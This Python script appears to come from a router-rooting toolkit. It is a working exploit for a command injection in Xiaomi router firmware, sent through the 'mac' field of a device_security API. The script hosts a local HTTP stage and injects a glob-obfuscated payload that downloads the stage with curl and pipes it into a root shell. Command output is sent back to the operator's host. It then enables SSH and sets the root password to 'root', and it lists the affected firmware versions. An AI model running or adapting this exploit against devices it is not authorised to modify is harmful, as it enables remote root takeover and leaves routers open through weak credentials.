#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""connect9: command injection via API/device_security/local_access/set_global_enable

The handler reads the whole parameter table at once (so the usual hackCheck /
macaddr validation does not run), upper-cases "mac" and interpolates it
unescaped into a root-level os.execute("milog.sh -m '<mac>'").

The payload has to survive that upper-casing: ';' and '&' are eaten by
urldecode_params (pipes and newlines instead), and paths are spelled with globs
because lowercase is not possible -- "$C/????" is a 4-character binary in the
second PATH entry (/usr/bin/curl on stock firmware) and
"/[!0-9][!0-9][!0-9][!0-9]/[!0-9][!0-9][!0-9][!0-9]/??/0" is /proc/self/fd/0.
The stage is sourced from the download pipe and only keeps its own output in
/tmp/.xq9_<pid>.

Affected firmware (static census of 60 ROMs, see
https://github.com/leafnsand/xiaomi-rp01-root ):
RP01 1.0.67, RP02 1.0.46, RP03 1.0.63, RP04 1.0.89, RP09 1.0.44, RN01 1.0.74,
RN02 1.0.64 (BE6500), RN04 1.0.94, RD01 1.0.52, RD02 1.0.39, RD03V2 2.0.12,
RD08 1.1.96
"""

import hashlib
import http.server
import os
import sys
import threading
import time
import urllib.parse

import xmir_base
from gateway import *

API = 'API/device_security/local_access/set_global_enable'

web_password = True
if len(sys.argv) > 1 and sys.argv[0].endswith('connect9.py') and sys.argv[1]:
    web_password = sys.argv[1]

try:
    gw = inited_gw
except NameError:
    gw = create_gateway(die_if_sshOk = False, web_login = web_password)

if os.name == 'nt':
    import shexec
    rule = 'XMiR-Patcher_' + hashlib.md5(sys.executable.lower().encode()).hexdigest()
    try:
        shexec.run('netsh.exe', f'advfirewall firewall add rule name={rule} dir=in '
                   f'action=allow "program={sys.executable}" enable=yes protocol=TCP',
                   directory = None)
    except OSError:
        print('WARN: cannot add the Windows Firewall rule')

lhost = os.environ.get('XMIR_LHOST')
if not lhost:
    try:
        with gw.api_request('API/xqsystem/fac_info', stream = True, timeout = 5) as resp:
            lhost = resp.raw._connection.sock.getsockname()[0]
    except Exception:
        pass
if not lhost or lhost == '0.0.0.0':
    raise ExploitNotWorked('Cannot detect the local address, set XMIR_LHOST manually')

token = ''
stage = b''
out = []
answered = threading.Event()


class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _check(self):
        if self.client_address[0] != gw.ip_addr or self.path not in (f'/{token}_S', f'/{token}_R'):
            self.send_error(404)
            return False
        return True

    def do_GET(self):
        if not self._check():
            return
        self.send_response(200)
        self.send_header('Content-Length', str(len(stage)))
        self.end_headers()
        self.wfile.write(stage)

    def do_POST(self):
        if not self._check():
            return
        out.append(self.rfile.read(int(self.headers.get('Content-Length') or 0)).decode('utf-8', 'replace'))
        self.send_response(200)
        self.send_header('Content-Length', '2')
        self.end_headers()
        self.wfile.write(b'ok')
        self.wfile.flush()
        answered.set()          # set only after the reply is on the wire


srv = http.server.ThreadingHTTPServer((lhost, 0), Handler)
port = srv.server_address[1]
threading.Thread(target = srv.serve_forever, daemon = True).start()
print(f'Local address: {lhost}, stage port: {port}')


def build_payload():
    url = 'HTTP://{}:{}/{}_S'.format(lhost, port, token)
    cmd = ("x' #\nA=${PATH#*:}\nC=${A%%:*}\n$C/???? " + url +
           "| . /[!0-9][!0-9][!0-9][!0-9]/[!0-9][!0-9][!0-9][!0-9]/??/0 #")
    return 'mac=' + urllib.parse.quote(cmd, safe = '') + '&enable=1'


def exec_cmd(cmd, die_on_error = True):
    """Run a shell command as root on the device, return its output."""
    global token, stage
    token = os.urandom(6).hex().upper()     # per command, so a late reply cannot
    stage = ('#!/bin/sh\nO=/tmp/.xq9_$$\n{\n' + cmd + '\n} >$O 2>&1\n'   # land on the next one
             f'curl -s -m 20 --data-binary @$O http://{lhost}:{port}/{token}_R >/dev/null 2>&1\n'
             'rm -f $O\n').encode()
    out.clear()
    answered.clear()
    try:
        gw.api_request(API, build_payload(), post = 'x-www-form', timeout = 10)
    except Exception:
        pass  # the HTTP answer is irrelevant, only the stage callback counts
    if not answered.wait(25):
        msg = ('The device did not call back (last API answer: HTTP {} {!r}). Check the '
               'WEB password, the firewall, XMIR_LHOST and whether /usr/bin/curl exists.'
               .format(gw.last_resp_code, str(gw.last_resp_text)[:100]))
        if not die_on_error:
            print('WARN:', msg)
            return None
        raise ExploitNotWorked('Exploit "device_security/set_global_enable" not working!!! ' + msg)
    return '\n'.join(out)


try:
    if 'uid=0(root)' not in exec_cmd('id'):
        raise ExploitNotWorked('Exploit "device_security/set_global_enable" not working!!!')

    print('Exploit "device_security/set_global_enable" detected!')

    for cmd in (r"sed -i 's/release/XXXXXX/g' /etc/init.d/dropbear",
                r"nvram set ssh_en=1 ; nvram set boot_wait=on ; nvram set bootdelay=3 ; nvram commit",
                r"echo -e 'root\nroot' > /tmp/psw.txt ; passwd root < /tmp/psw.txt",
                r"/etc/init.d/dropbear enable"):
        exec_cmd(cmd, die_on_error = False)

    print('Run SSH server on port 22 ...')
    exec_cmd(r"/etc/init.d/dropbear restart", die_on_error = False)
    exec_cmd(r"logger -t XMiR ___completed___", die_on_error = False)

    time.sleep(0.5)

    gw.post_connect(exec_cmd)
finally:
    srv.shutdown()
    srv.server_close()
